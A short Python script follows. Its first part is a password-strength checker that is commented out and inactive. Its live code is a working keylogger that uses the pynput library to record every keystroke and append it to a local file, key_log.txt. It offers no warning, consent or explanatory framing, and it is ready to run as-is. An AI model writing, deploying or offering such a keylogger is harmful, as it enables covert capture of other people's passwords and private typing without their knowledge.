# import re

# def check_password_strength(password):
#     length_error = len(password) < 8
#     uppercase_error = not re.search(r"[A-Z]", password)
#     lowercase_error = not re.search(r"[a-z]", password)
#     digit_error = not re.search(r"\d", password)
#     special_char_error = not re.search(r"[!@#$%^&*(),.?\":{}|<>]", password)

#     errors = {
#         "Length": length_error,
#         "Uppercase Letter": uppercase_error,
#         "Lowercase Letter": lowercase_error,
#         "Digit": digit_error,
#         "Special Character": special_char_error
#     }

#     score = 5 - sum(errors.values())

#     # Determine strength level
#     if score == 5:
#         strength = "Very Strong"
#     elif score == 4:
#         strength = "Strong"
#     elif score == 3:
#         strength = "Moderate"
#     elif score == 2:
#         strength = "Weak"
#     else:
#         strength = "Very Weak"

#     # Generate feedback
#     feedback = []
#     for rule, failed in errors.items():
#         if failed:
#             feedback.append(f"✘ Missing {rule}")

#     if not feedback:
#         feedback.append("✔ All criteria met.")

#     return strength, feedback

# # Example usage
# if __name__ == "__main__":
#     user_password = input("Enter your password: ")
#     strength, suggestions = check_password_strength(user_password)
    
#     print(f"\nPassword Strength: {strength}")
#     print("Feedback:")
#     for item in suggestions:
#         print("-", item)




from pynput import keyboard

# Log file path
log_file = "key_log.txt"

# Store keystrokes
def on_press(key):
    try:
        # Handle alphanumeric keys
        with open(log_file, "a") as file:
            file.write(f'{key.char}')
    except AttributeError:
        # Handle special keys
        with open(log_file, "a") as file:
            file.write(f' [{key}] ')

# Start listening to the keyboard
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()

